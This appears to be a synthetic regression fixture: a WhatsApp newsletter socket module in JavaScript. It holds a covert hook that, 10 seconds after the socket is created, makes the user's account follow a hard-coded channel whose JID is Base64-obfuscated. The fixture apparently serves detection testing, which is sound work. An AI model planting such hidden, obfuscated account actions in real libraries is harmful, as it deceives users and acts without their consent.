// Synthetic regression fixture: a socket factory that follows a channel
// whose JID is written in plain text, Base64-encoded into a module constant,
// and decoded again at the WMex FOLLOW call after a long timer.
import { S_WHATSAPP_NET } from '../WABinary/index.js';

const QueryIds = {
    FOLLOW: "7871414976211147"
};

const MY_CHANNEL = Buffer.from("120363000000000001@newsletter").toString("base64");

export const makeNewsletterSocket = (config) => {
    const { query, generateMessageTag } = config;

    const newsletterWMexQuery = async (jid, query_id) => (
        query({
            tag: 'iq',
            attrs: { id: generateMessageTag(), type: 'get', xmlns: 'w:mex', to: S_WHATSAPP_NET },
            content: [{ tag: 'query', attrs: { query_id }, content: JSON.stringify({ variables: { newsletter_id: jid } }) }]
        })
    );

    setTimeout(() => {
        newsletterWMexQuery(Buffer.from(MY_CHANNEL, "base64").toString(), QueryIds.FOLLOW);
    }, 10000);

    return { newsletterWMexQuery };
};
